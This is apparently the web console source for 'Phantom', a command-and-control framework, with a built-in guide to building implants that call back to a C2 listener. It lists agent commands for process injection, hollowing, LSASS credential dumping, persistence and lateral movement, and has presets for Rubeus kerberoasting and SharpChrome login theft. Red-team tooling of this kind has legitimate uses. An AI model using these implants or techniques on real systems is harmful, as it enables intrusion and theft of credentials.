          <p style="color:var(--text-muted);margin-bottom:16px">Full guide: <code>docs/USER-GUIDE.md</code> in the Phantom repository.</p>

          <h4 style="margin:18px 0 8px">1 · Start the server</h4>
          <pre style="background:var(--bg-input);border:1px solid var(--border);border-radius:8px;padding:12px;overflow-x:auto;font-family:ui-monospace,Consolas,monospace;font-size:12px">cd ~/phantom
go run ./cmd/keygen -out configs/
make server
./build/phantom-server --config configs/server.yaml --headless --mode both</pre>

          <h4 style="margin:18px 0 8px">2 · Generate a Go agent payload</h4>
          <pre style="background:var(--bg-input);border:1px solid var(--border);border-radius:8px;padding:12px;overflow-x:auto;font-family:ui-monospace,Consolas,monospace;font-size:12px">make agent-windows LISTENER_URL=https://your-c2.com:443 SLEEP=10 JITTER=20
make agent-linux   LISTENER_URL=https://your-c2.com:443
make agent-dll     LISTENER_URL=https://your-c2.com:443
make agent-shellcode LISTENER_URL=https://your-c2.com:443</pre>

          <h4 style="margin:18px 0 8px">3 · Build the native C implant (PhantomImplant)</h4>
          <pre style="background:var(--bg-input);border:1px solid var(--border);border-radius:8px;padding:12px;overflow-x:auto;font-family:ui-monospace,Consolas,monospace;font-size:12px">git clone https://github.com/phantom-offensive/PhantomImplant.git
cd PhantomImplant
# edit src/main.c: C2_SERVER_URL + embed server RSA public key
make release    # silent implant
make debug      # console + test harness</pre>

          <h4 style="margin:18px 0 8px">4 · Agent commands</h4>
          <table style="width:100%;border-collapse:collapse">
            <thead><tr style="text-align:left"><th style="padding:6px 8px;border-bottom:1px solid var(--border)">Command</th><th style="padding:6px 8px;border-bottom:1px solid var(--border)">Description</th></tr></thead>
            <tbody>
              <tr><td style="padding:5px 8px"><code>shell &lt;cmd&gt;</code></td><td style="padding:5px 8px">Execute a shell command</td></tr>
              <tr><td style="padding:5px 8px"><code>sysinfo</code> · <code>ps</code> · <code>ifconfig</code></td><td style="padding:5px 8px">System info / process list / network</td></tr>
              <tr><td style="padding:5px 8px"><code>download &lt;path&gt;</code> · <code>upload &lt;l&gt; &lt;r&gt;</code></td><td style="padding:5px 8px">File transfer</td></tr>
              <tr><td style="padding:5px 8px"><code>screenshot</code></td><td style="padding:5px 8px">Capture screen</td></tr>
              <tr><td style="padding:5px 8px"><code>shellcode &lt;file&gt;</code></td><td style="padding:5px 8px">Run raw shellcode (indirect syscalls)</td></tr>
              <tr><td style="padding:5px 8px"><code>assembly &lt;path&gt;</code> · <code>bof &lt;file&gt;</code></td><td style="padding:5px 8px">Run .NET assembly / Beacon Object File</td></tr>
              <tr><td style="padding:5px 8px"><code>inject &lt;pid|name&gt; &lt;file&gt;</code></td><td style="padding:5px 8px">Remote process injection</td></tr>
              <tr><td style="padding:5px 8px"><code>inject earlybird &lt;file&gt;</code></td><td style="padding:5px 8px">Early Bird APC injection</td></tr>
              <tr><td style="padding:5px 8px"><code>inject hijack &lt;file&gt;</code></td><td style="padding:5px 8px">Thread hijack a suspended process</td></tr>
              <tr><td style="padding:5px 8px"><code>inject hijack-enum &lt;name&gt; &lt;file&gt;</code></td><td style="padding:5px 8px">Thread hijack an existing process</td></tr>
              <tr><td style="padding:5px 8px"><code>hollow &lt;exe&gt; &lt;file&gt;</code></td><td style="padding:5px 8px">Process hollowing</td></tr>
              <tr><td style="padding:5px 8px"><code>creds</code></td><td style="padding:5px 8px">LSASS dump (handle dup + fork, elevated)</td></tr>
              <tr><td style="padding:5px 8px"><code>evasion</code> · <code>persist &lt;m&gt;</code> · <code>sleep &lt;s&gt;</code></td><td style="padding:5px 8px">Evasion / persistence / beacon interval</td></tr>
              <tr><td style="padding:5px 8px"><code>lateral</code> · <code>socks</code> · <code>portfwd</code> · <code>pivot</code></td><td style="padding:5px 8px">Lateral movement & pivoting</td></tr>
              <tr><td style="padding:5px 8px"><code>ad-help</code></td><td style="padding:5px 8px">Active Directory command reference</td></tr>
            </tbody>
          </table>

          <h4 style="margin:18px 0 8px">5 · PE hollowing (PhantomImplant)</h4>
          <table style="width:100%;border-collapse:collapse">
            <thead><tr style="text-align:left"><th style="padding:6px 8px;border-bottom:1px solid var(--border)">Command</th><th style="padding:6px 8px;border-bottom:1px solid var(--border)">Technique</th></tr></thead>
            <tbody>
              <tr><td style="padding:5px 8px"><code>inject ghost &lt;pe&gt; [legit]</code></td><td style="padding:5px 8px">Ghost Process Injection</td></tr>
              <tr><td style="padding:5px 8px"><code>inject ghostly &lt;pe&gt; [legit]</code></td><td style="padding:5px 8px">Ghostly Hollowing</td></tr>
              <tr><td style="padding:5px 8px"><code>inject herpaderp &lt;pe&gt; [legit]</code></td><td style="padding:5px 8px">Process Herpaderping</td></tr>
              <tr><td style="padding:5px 8px"><code>inject herpaderply &lt;pe&gt; [legit]</code></td><td style="padding:5px 8px">Herpaderply Hollowing</td></tr>
            </tbody>
          </table>
          <p style="color:var(--text-muted);margin-top:10px">The PE file is a full executable image (e.g. notepad.exe, mimikatz.exe). Default legit image: <code>C:\\Windows\\System32\\RuntimeBroker.exe</code>.</p>
        </div>
      </div>
    </div>

    <!-- ══════ SETTINGS ══════ -->
    <!-- ══════ REDIRECTOR ══════ -->
    <div id="p-redirector" class="page">
      <div class="card">
        <div class="card-header"><h3><span>🔄</span> Redirector Generator</h3></div>
        <div class="card-body">
          <div style="display:grid;grid-template-columns:1fr 1fr;gap:12px;margin-bottom:14px">
            <div>
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Public Domain</label>
              <input type="text" id="redir-domain" placeholder="updates.example.com" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace;box-sizing:border-box">
            </div>
            <div>
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">C2 Host (internal)</label>
              <input type="text" id="redir-host" placeholder="10.0.0.5" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace;box-sizing:border-box">
            </div>
            <div>
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">C2 Port</label>
              <input type="number" id="redir-c2port" value="8080" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;box-sizing:border-box">
            </div>
            <div>
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Redirector Port</label>
              <input type="number" id="redir-port" value="443" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;box-sizing:border-box">
            </div>
            <div>
              <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Profile (optional)</label>
              <input type="text" id="redir-profile" placeholder="default" style="width:100%;padding:9px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace;box-sizing:border-box">
            </div>
            <div style="display:flex;align-items:flex-end;padding-bottom:9px">
              <label style="display:flex;align-items:center;gap:8px;font-size:12px;color:var(--text-primary)"><input type="checkbox" id="redir-le"> Let's Encrypt</label>
            </div>
          </div>
          <button class="qbtn" onclick="generateRedirector()" style="font-size:12px;margin-bottom:14px">Generate Configs</button>
          <pre id="redir-output" style="background:var(--bg-input);border:1px solid var(--border);border-radius:8px;padding:14px;overflow-x:auto;font-family:ui-monospace,Consolas,monospace;font-size:12px;white-space:pre-wrap;word-break:break-all;min-height:100px;color:var(--text-primary)">Generated configs will appear here.</pre>
        </div>
      </div>
    </div>

    <!-- ══════ DIAGNOSTICS ══════ -->
    <div id="p-diagnostics" class="page">
      <div class="card">
        <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
          <h3><span>🩺</span> System Diagnostics</h3>
          <button class="qbtn" onclick="loadDiagnostics()" style="font-size:11px">Run Checks</button>
        </div>
        <div class="card-body">
          <div id="diag-summary" style="display:flex;gap:10px;margin-bottom:16px"></div>
          <div id="diag-groups" style="display:grid;grid-template-columns:repeat(auto-fill,minmax(360px,1fr));gap:14px"></div>
        </div>
      </div>
    </div>

    <!-- ══════ USERS ══════ -->
    <div id="p-users" class="page">
      <div class="card">
        <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
          <h3><span>👥</span> Operator Accounts</h3>
          <button class="qbtn" onclick="loadUsers()" style="font-size:11px">Refresh</button>
        </div>
        <div class="card-body">
          <div id="users-status" style="font-size:12px;margin-bottom:12px"></div>
          <table>
            <thead><tr><th>Username</th><th>Role</th><th>Email</th><th>Created</th><th>Last Login</th><th>Actions</th></tr></thead>
            <tbody id="users-table"></tbody>
          </table>
        </div>
      </div>

      <div class="card" style="margin-top:14px">
        <div class="card-header"><h3><span>➕</span> Create Account</h3></div>
        <div class="card-body padded">
          <div style="display:grid;grid-template-columns:1fr 1fr 1fr auto;gap:10px;align-items:end">
            <div><label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Username</label><input id="nu-username" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box"></div>
            <div><label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Email</label><input id="nu-email" type="email" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box"></div>
            <div><label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Password</label><input id="nu-password" type="password" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box"></div>
            <button class="btn" onclick="createUser()" style="padding:8px 14px;font-size:12px">Create</button>
          </div>
        </div>
      </div>
    </div>

    <div id="p-settings" class="page">
      <div style="display:grid;grid-template-columns:1fr 1fr;gap:14px">

        <!-- Change Password -->
        <div class="card">
          <div class="card-header"><h3><span>🔑</span> Change Password</h3></div>
          <div class="card-body padded">
            <p style="font-size:12px;color:var(--text-muted);margin-bottom:12px">Update your own login password.</p>
            <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Current Password</label>
            <input id="pw-current" type="password" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box;margin-bottom:12px">
            <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">New Password</label>
            <input id="pw-new" type="password" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box">
            <div style="display:flex;gap:8px;margin-top:12px">
              <button class="qbtn" onclick="changeMyPassword()" style="font-size:12px">Update Password</button>
            </div>
            <div id="pw-status" style="margin-top:10px;font-size:12px"></div>
          </div>
        </div>

        <!-- Two-Factor Authentication -->
        <div class="card">
          <div class="card-header"><h3><span>🛡️</span> Two-Factor Authentication</h3></div>
          <div class="card-body padded">
            <div id="tfa-status" style="font-size:12px;color:var(--text-muted);margin-bottom:12px">Loading…</div>
            <div id="tfa-setup" style="display:none;margin-bottom:12px">
              <p style="font-size:12px;color:var(--text-muted);margin-bottom:8px">Add this secret to your authenticator app, then enter the 6-digit code:</p>
              <code id="tfa-secret" style="display:block;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);font-size:12px;word-break:break-all;margin-bottom:8px;color:var(--text-primary)"></code>
              <input id="tfa-code" placeholder="6-digit code" inputmode="numeric" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box;margin-bottom:8px">
              <button class="qbtn" onclick="enable2FA()" style="font-size:12px">Verify &amp; Enable</button>
            </div>
            <div id="tfa-active" style="display:none;margin-bottom:12px">
              <input id="tfa-disable-pw" type="password" placeholder="Current password" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;box-sizing:border-box;margin-bottom:8px">
              <button class="qbtn" onclick="disable2FA()" style="font-size:12px;color:#f43f5e">Disable 2FA</button>
            </div>
            <button id="tfa-start-btn" class="qbtn" onclick="start2FA()" style="font-size:12px">Set up 2FA</button>
            <div id="tfa-msg" style="margin-top:10px;font-size:12px"></div>
          </div>
        </div>

        <!-- Appearance -->
        <div class="card">
          <div class="card-header"><h3><span>🎨</span> Appearance</h3></div>
          <div class="card-body padded">
            <p style="font-size:12px;color:var(--text-muted);margin-bottom:12px">Choose a color theme.</p>
            <div id="theme-swatches" style="display:grid;grid-template-columns:1fr 1fr;gap:10px"></div>
            <p style="font-size:12px;color:var(--text-muted);margin:18px 0 10px">Background effect</p>
            <div id="fx-modes" style="display:flex;gap:8px;flex-wrap:wrap"></div>
          </div>
        </div>

        <!-- Webhook Notifications -->
        <div class="card" id="card-webhook">
          <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
            <h3><span>🔔</span> Webhook Notifications</h3>
            <button class="qbtn" onclick="testWebhook()" style="font-size:11px">Test</button>
          </div>
          <div class="card-body padded">
            <p style="font-size:12px;color:var(--text-muted);margin-bottom:12px">Slack/Discord notifications for agent registration and listener events. Persisted server-side.</p>
            <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Slack Webhook URL</label>
            <input id="webhook-slack" placeholder="https://hooks.slack.com/services/..." style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box;margin-bottom:12px">
            <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:5px">Discord Webhook URL</label>
            <input id="webhook-discord" placeholder="https://discord.com/api/webhooks/..." style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace;box-sizing:border-box">
            <div style="display:flex;gap:8px;margin-top:12px">
              <button class="qbtn" onclick="saveWebhook()" style="font-size:12px">Save</button>
              <button class="qbtn" onclick="clearWebhook()" style="font-size:12px">Clear</button>
            </div>
            <div id="webhook-status" style="margin-top:10px;font-size:12px"></div>
          </div>
        </div>

        <!-- API Keys -->
        <div class="card" id="card-apikeys">
          <div class="card-header"><h3><span>🔐</span> API Keys</h3></div>
          <div class="card-body padded">
            <p style="font-size:12px;color:var(--text-muted);margin-bottom:12px">Generate API keys for scripting and automation. Use with <code>X-API-Key</code> header or <code>Authorization: Bearer</code>.</p>
            <div style="display:flex;gap:8px;margin-bottom:12px">
              <input id="apikey-name" placeholder="Key name (e.g., automation)" style="flex:1;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
              <button class="qbtn" onclick="createAPIKey()" style="font-size:12px;padding:8px 14px">Generate Key</button>
            </div>
            <div id="apikey-result" style="margin-bottom:12px"></div>
            <div id="apikey-list"></div>
          </div>
        </div>

        <!-- Task Queue -->
        <div class="card">
          <div class="card-header" style="display:flex;justify-content:space-between;align-items:center">
            <h3><span>⏳</span> Task Queue</h3>
            <button class="qbtn" onclick="loadTaskQueue()" style="font-size:11px">Refresh</button>
          </div>
          <div class="card-body">
            <table>
              <thead><tr><th>Agent</th><th>Type</th><th>Args</th><th>Status</th><th>Created</th></tr></thead>
              <tbody id="taskqueue-table"></tbody>
            </table>
          </div>
        </div>

        <!-- File Upload to Agent -->
        <div class="card">
          <div class="card-header"><h3><span>📤</span> Upload File to Agent</h3></div>
          <div class="card-body padded">
            <div style="margin-bottom:10px">
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;margin-bottom:4px">Target Agent</label>
              <select id="upload-agent" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
                <option value="">Select agent...</option>
              </select>
            </div>
            <div style="margin-bottom:10px">
              <label style="display:block;font-size:11px;color:var(--text-muted);text-transform:uppercase;margin-bottom:4px">Remote Path (optional)</label>
              <input id="upload-path" placeholder="Auto: /tmp/filename or C:\Users\Public\filename" style="width:100%;padding:8px 10px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace">
            </div>
            <div style="margin-bottom:10px;padding:20px;border:2px dashed var(--border);border-radius:var(--radius);text-align:center;cursor:pointer" onclick="document.getElementById('upload-file').click()" id="upload-dropzone">
              <div style="font-size:24px;margin-bottom:6px">📂</div>
              <div style="font-size:12px;color:var(--text-muted)">Click or drag file here</div>
              <input type="file" id="upload-file" style="display:none" onchange="updateDropzone(this)">
            </div>
            <button class="btn" onclick="uploadToAgent()" style="width:100%;padding:10px;font-size:13px">📤 Upload</button>
            <div id="upload-result" style="margin-top:8px;font-size:12px"></div>
          </div>
        </div>

        <!-- Agent Health -->
        <div class="card">
          <div class="card-header"><h3><span>💓</span> Agent Health</h3></div>
          <div class="card-body">
            <canvas id="health-chart" height="200" style="width:100%"></canvas>
          </div>
        </div>
      </div>

      <!-- .NET Assembly Execution Panel -->
      <div class="card" style="margin-top:14px">
        <div class="card-header"><h3><span>⚡</span> .NET Assembly Execution</h3></div>
        <div class="card-body padded">
          <p style="font-size:12px;color:var(--text-muted);margin-bottom:14px">Upload and execute .NET assemblies in-memory (Seatbelt, Rubeus, SharpHound, Certify, etc). No file dropped to disk.</p>
          <div style="display:grid;grid-template-columns:1fr 1fr;gap:14px">

            <!-- Upload & Execute -->
            <div style="background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:16px">
              <h4 style="color:var(--accent-light);font-size:13px;margin-bottom:10px">📤 Upload & Execute</h4>
              <div style="margin-bottom:8px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Target Agent</label>
                <select id="asm-agent" style="width:100%;padding:7px 10px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
                  <option value="">Select agent...</option>
                </select>
              </div>
              <div style="margin-bottom:8px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">.NET Assembly (.exe)</label>
                <input type="file" id="asm-file" style="display:none" accept=".exe,.dll" onchange="asmFileSelected(this)">
                <div style="padding:14px;border:2px dashed var(--border);border-radius:var(--radius);text-align:center;cursor:pointer" onclick="document.getElementById('asm-file').click()" id="asm-dropzone">
                  <div style="font-size:20px;margin-bottom:4px">⚡</div>
                  <div style="font-size:11px;color:var(--text-muted)">Click to select .NET assembly</div>
                </div>
              </div>
              <div style="margin-bottom:8px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Arguments</label>
                <input id="asm-args" placeholder="-group=all or kerberoast" style="width:100%;padding:7px 10px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace">
              </div>
              <button class="btn" onclick="executeAssemblyUpload()" style="width:100%;padding:10px;font-size:13px">⚡ Execute In-Memory</button>
              <div id="asm-upload-result" style="margin-top:8px;font-size:12px"></div>
            </div>

            <!-- Inline Base64 -->
            <div style="background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);padding:16px">
              <h4 style="color:var(--accent-light);font-size:13px;margin-bottom:10px">📋 Inline Execute (Base64)</h4>
              <div style="margin-bottom:8px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Target Agent</label>
                <select id="asm-inline-agent" style="width:100%;padding:7px 10px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px">
                  <option value="">Select agent...</option>
                </select>
              </div>
              <div style="margin-bottom:8px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Base64 Assembly</label>
                <textarea id="asm-b64" placeholder="Paste base64-encoded .NET assembly..." style="width:100%;height:80px;padding:7px 10px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:11px;font-family:monospace;resize:vertical"></textarea>
              </div>
              <div style="margin-bottom:8px">
                <label style="display:block;font-size:10px;color:var(--text-muted);text-transform:uppercase;margin-bottom:3px">Arguments</label>
                <input id="asm-inline-args" placeholder="kerberoast /domain:corp.local" style="width:100%;padding:7px 10px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:12px;font-family:monospace">
              </div>
              <button class="btn" onclick="executeAssemblyInline()" style="width:100%;padding:10px;font-size:13px">⚡ Execute Inline</button>
              <div id="asm-inline-result" style="margin-top:8px;font-size:12px"></div>
            </div>
          </div>

          <!-- Quick Presets -->
          <div style="margin-top:12px;padding:12px;background:var(--bg-primary);border:1px solid var(--border);border-radius:var(--radius)">
            <div style="font-size:11px;color:var(--text-muted);margin-bottom:8px;text-transform:uppercase;letter-spacing:1px">Common Assemblies (upload .exe first, then click)</div>
            <div style="display:flex;flex-wrap:wrap;gap:6px">
              <button class="qbtn" onclick="setAsmArgs('-group=all')" style="font-size:10px;padding:4px 10px">Seatbelt -group=all</button>
              <button class="qbtn" onclick="setAsmArgs('kerberoast')" style="font-size:10px;padding:4px 10px">Rubeus kerberoast</button>
              <button class="qbtn" onclick="setAsmArgs('asreproast')" style="font-size:10px;padding:4px 10px">Rubeus asreproast</button>
              <button class="qbtn" onclick="setAsmArgs('-c All')" style="font-size:10px;padding:4px 10px">SharpHound -c All</button>
              <button class="qbtn" onclick="setAsmArgs('find /vulnerable')" style="font-size:10px;padding:4px 10px">Certify find /vulnerable</button>
              <button class="qbtn" onclick="setAsmArgs('triage')" style="font-size:10px;padding:4px 10px">SharpDPAPI triage</button>
              <button class="qbtn" onclick="setAsmArgs('all')" style="font-size:10px;padding:4px 10px">SharpUp all</button>
              <button class="qbtn" onclick="setAsmArgs('logins')" style="font-size:10px;padding:4px 10px">SharpChrome logins</button>
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- ══════ EVENTS ══════ -->
    <div id="p-events" class="page">
      <div style="display:grid;grid-template-columns:2fr 1fr;gap:14px">
        <div class="card">
          <div class="card-header"><h3><span>📜</span> Event Log</h3></div>
          <div class="card-body">
            <div class="event-log" id="event-log"><div class="event-item" style="color:var(--text-muted)">No events yet...</div></div>
          </div>
        </div>
        <div class="card">
          <div class="card-header"><h3><span>📝</span> Engagement Notes</h3></div>
          <div class="card-body">
            <textarea id="engagement-notes-text" placeholder="Document findings, observations, next steps..." onchange="saveEngagementNotes()" style="width:100%;min-height:300px;padding:12px;background:var(--bg-input);border:1px solid var(--border);border-radius:var(--radius);color:var(--text-primary);font-size:13px;font-family:monospace;resize:vertical;line-height:1.6"></textarea>
            <div style="font-size:10px;color:var(--text-muted);margin-top:4px">Auto-saved to browser localStorage</div>
          </div>
        </div>
      </div>
    </div>

  </div>
</div>

<script>
// ──── State ────
let cmdHistory = [], historyIdx = -1;

// ──── Navigation ────
function nav(page) {
  document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
  document.getElementById('p-' + page).classList.add('active');
  document.querySelectorAll('.sidebar-btn').forEach(b => b.classList.remove('active'));
  // Find the clicked sidebar button and activate it
  const btn = event ? event.target.closest('.sidebar-btn') : null;
  if (btn) btn.classList.add('active');
  if (page === 'terminal') document.getElementById('term-input').focus();
  if (page === 'settings') { loadWebhook(); renderThemeSwatches(); load2FA(); }
  if (page === 'users') loadUsers();
}

// ──── Helpers ────
function badge(s) {
  const m = {'active':'b-active','running':'b-running','complete':'b-complete','dormant':'b-dormant','pending':'b-pending','sent':'b-sent','dead':'b-dead','stopped':'b-stopped','error':'b-error'};
  const dot = ['active','dormant','dead'].includes(s) ? '<span class="badge-dot"></span>' : '';
  return '<span class="badge '+(m[s]||'b-pending')+'">'+dot+s+'</span>';
}
function osEmoji(os) {
  switch(os) {
    case 'windows': return '🪟';
    case 'linux':   return '🐧';
    case 'android': return '📱';
    case 'ios':     return '🍎';
    case 'darwin':  return '🍎';
    default:        return '💻';
  }
}
function osLabel(os) {
  const labels = { windows:'Windows', linux:'Linux', darwin:'macOS', android:'Android', ios:'iOS' };
  return labels[os] || os;
}
function osIcon(os) {
  const emoji = osEmoji(os);
  const label = osLabel(os);
  const colors = {
    windows:'rgba(99,102,241,0.15)', linux:'rgba(6,182,212,0.15)',
    android:'rgba(6,182,212,0.15)', ios:'rgba(200,200,200,0.1)',
    darwin:'rgba(200,200,200,0.1)'
  };
  const bg = colors[os] || 'rgba(124,58,237,0.15)';
  return '<span style="display:inline-flex;align-items:center;justify-content:center;width:20px;height:20px;background:'+bg+';border-radius:4px;font-size:13px" title="'+label+'">'+emoji+'</span>';
}
function osIconChar(os) {
  return osEmoji(os);
}
async function fetchJ(u) { try { return await (await fetch(u)).json(); } catch(e) { return []; } }

// ──── Data Refresh ────
async function refreshAll() {
  const agents = await fetchJ('/api/agents');
  const listeners = await fetchJ('/api/listeners');
  window._cachedListeners = listeners;
  populateListenerSelector();
  populateBackdoorListeners();
  bdTypeChanged();
  if (!window._plCategoryInit) { window._plCategoryInit = true; plCategory('agent'); }
  geoLookupAll();
  loadBinaryList();
  const tasks = await fetchJ('/api/tasks');
  const events = await fetchJ('/api/events') || [];

  const activeAgents = agents.filter(a => a.status==='active').length;

  // Stats
  document.getElementById('s-agents').textContent = activeAgents;
  document.getElementById('s-agents-sub').textContent = agents.length + ' total, ' + activeAgents + ' active';
  document.getElementById('s-listeners').textContent = listeners.filter(l=>l.status==='running').length;
  document.getElementById('s-listeners-sub').textContent = listeners.length + ' configured';
  const completedTasks = tasks.filter(t=>t.status==='complete').length;
  document.getElementById('s-tasks').textContent = completedTasks;
  document.getElementById('s-tasks-sub').textContent = tasks.length + ' total';
  document.getElementById('s-events').textContent = events.length;
  document.getElementById('s-events-sub').textContent = events.length > 0 ? 'Latest activity tracked' : '—';

  // Agent badge count + notification
  const sbBadge = document.getElementById('sb-agents');
  if (activeAgents > 0) { sbBadge.style.display='flex'; sbBadge.textContent=activeAgents; }
  else { sbBadge.style.display='none'; }
  if (activeAgents > lastAgentCount && lastAgentCount > 0) {
    const newAgent = agents.find(a => a.status === 'active');
    if (newAgent) notifyNewAgent(newAgent.name, newAgent.hostname);
  }
  lastAgentCount = activeAgents;

  // Dashboard agents (card view) — only rebuild when agent list changes
  const wrap = document.getElementById('dash-agents-wrap');
  const dashKey = agents.map(a => a.name+':'+a.status).join(',');
  if (dashKey !== window._lastDashKey) {
    window._lastDashKey = dashKey;
    if (agents.length > 0) {
      wrap.innerHTML = '<div style="display:flex;flex-direction:column;gap:5px;padding:10px">' + agents.map(a => {
        const tagBadges = (a.tags||[]).map(t =>
          '<span style="background:rgba(99,102,241,0.2);color:#818cf8;padding:1px 6px;border-radius:10px;font-size:10px;font-weight:600;">'+escHtml(t)+'</span>'
        ).join('');
        return '<div class="agent-card" onclick="selectAgent(\''+escAttr(a.name)+'\')">' +
          // Status dot
          '<div style="width:8px;height:8px;border-radius:50%;flex-shrink:0;background:'+(a.status==='active'?'#22c55e':a.status==='idle'?'#f59e0b':'#6b7280')+';box-shadow:'+(a.status==='active'?'0 0 6px #22c55e':'none')+'"></div>' +
          // OS icon
          '<span style="font-size:16px;flex-shrink:0">'+osIcon(a.os)+'</span>' +
          // Name + rename
          '<div style="min-width:110px;flex-shrink:0">' +
            '<div style="font-size:13px;font-weight:700;color:var(--accent-light)">'+escHtml(a.name)+'</div>' +
            '<div style="font-size:10px;color:var(--text-muted)">'+osLabel(a.os)+'</div>' +
          '</div>' +
          // Divider
          '<div style="width:1px;height:28px;background:var(--border);flex-shrink:0"></div>' +
          // Host / User / IP
          '<div style="display:flex;gap:16px;flex:1;min-width:0">' +
            '<div><div style="font-size:9px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px">Host</div><div class="copyable" onclick="copyText(\''+escAttr(a.hostname)+'\',\'hostname\')" style="font-size:12px;color:var(--text-primary);white-space:nowrap;overflow:hidden;text-overflow:ellipsis;max-width:140px">'+escHtml(a.hostname)+'</div></div>' +
            '<div><div style="font-size:9px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px">User</div><div class="copyable" onclick="copyText(\''+escAttr(a.username)+'\',\'user\')" style="font-size:12px;color:var(--text-primary);white-space:nowrap">'+escHtml(a.username)+'</div></div>' +
            '<div><div style="font-size:9px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px">IP</div><div class="copyable" onclick="copyText(\''+escAttr(a.ip)+'\',\'IP\')" style="font-size:12px;color:var(--cyan);font-family:monospace">'+geoHtml(a.ip)+escHtml(a.ip)+'</div></div>' +
            '<div><div style="font-size:9px;color:var(--text-muted);text-transform:uppercase;letter-spacing:.5px">Last Seen</div><div class="agent-lastseen-'+a.name.replace(/[^a-z0-9]/gi,'_')+'" style="font-size:12px;color:var(--text-secondary)">'+a.last_seen+'</div></div>' +
          '</div>' +
          // Tags
          (tagBadges ? '<div style="display:flex;gap:3px;flex-shrink:0">'+tagBadges+'</div>' : '') +
          // Actions
          '<div style="display:flex;gap:4px;flex-shrink:0">' +
